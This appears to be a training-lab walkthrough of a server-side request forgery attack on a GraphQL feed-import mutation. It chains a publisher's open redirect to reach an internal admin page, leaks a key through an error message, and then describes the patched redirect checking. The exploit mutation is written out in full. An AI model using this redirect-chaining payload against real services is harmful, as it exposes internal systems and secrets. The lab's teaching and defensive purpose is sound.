# GQL-05 · A path on a trusted host

**Account:** `maya.chen` (API key from **Settings → API keys**) · **Endpoint:** `POST /graphql`

## 1. See the mutation work

```graphql
mutation { addPublisherFeed(input: {publisher: HARBOR, path: "/rss.xml"}) { feed { title url } itemCount } }
```

adds *Harbor Weekly* with 5 items. The origin comes from the publisher (`http://www.harbor-weekly.example` or
`http://www.northwind-news.example`); only the path is yours, and it must start with `/`. A path that is not a feed
returns the error *Not a valid feed. The server returned: …* with the start of the page.

## 2. Use the trusted host's redirect

Northwind's `/out?url=<address>` answers `302` to any address, and the feeds service follows redirects:

```graphql
mutation {
  addPublisherFeed(input: {publisher: NORTHWIND, path: "/out?url=http://admin.nexalink.internal/editorial"}) {
    feed { title } itemCount
  }
}
```

The error quotes the Ops Console's editorial page: *Editorial desk key: <key>*. The dashboard marks the lab solved.

## 3. What the patched build does

The patched build fetches with `safe_fetch`, which follows redirects itself and checks every new address (R6). The
second hop resolves to a private address: *We couldn't fetch that URL.*, blocked on the dashboard. Publisher feeds
are added as before.
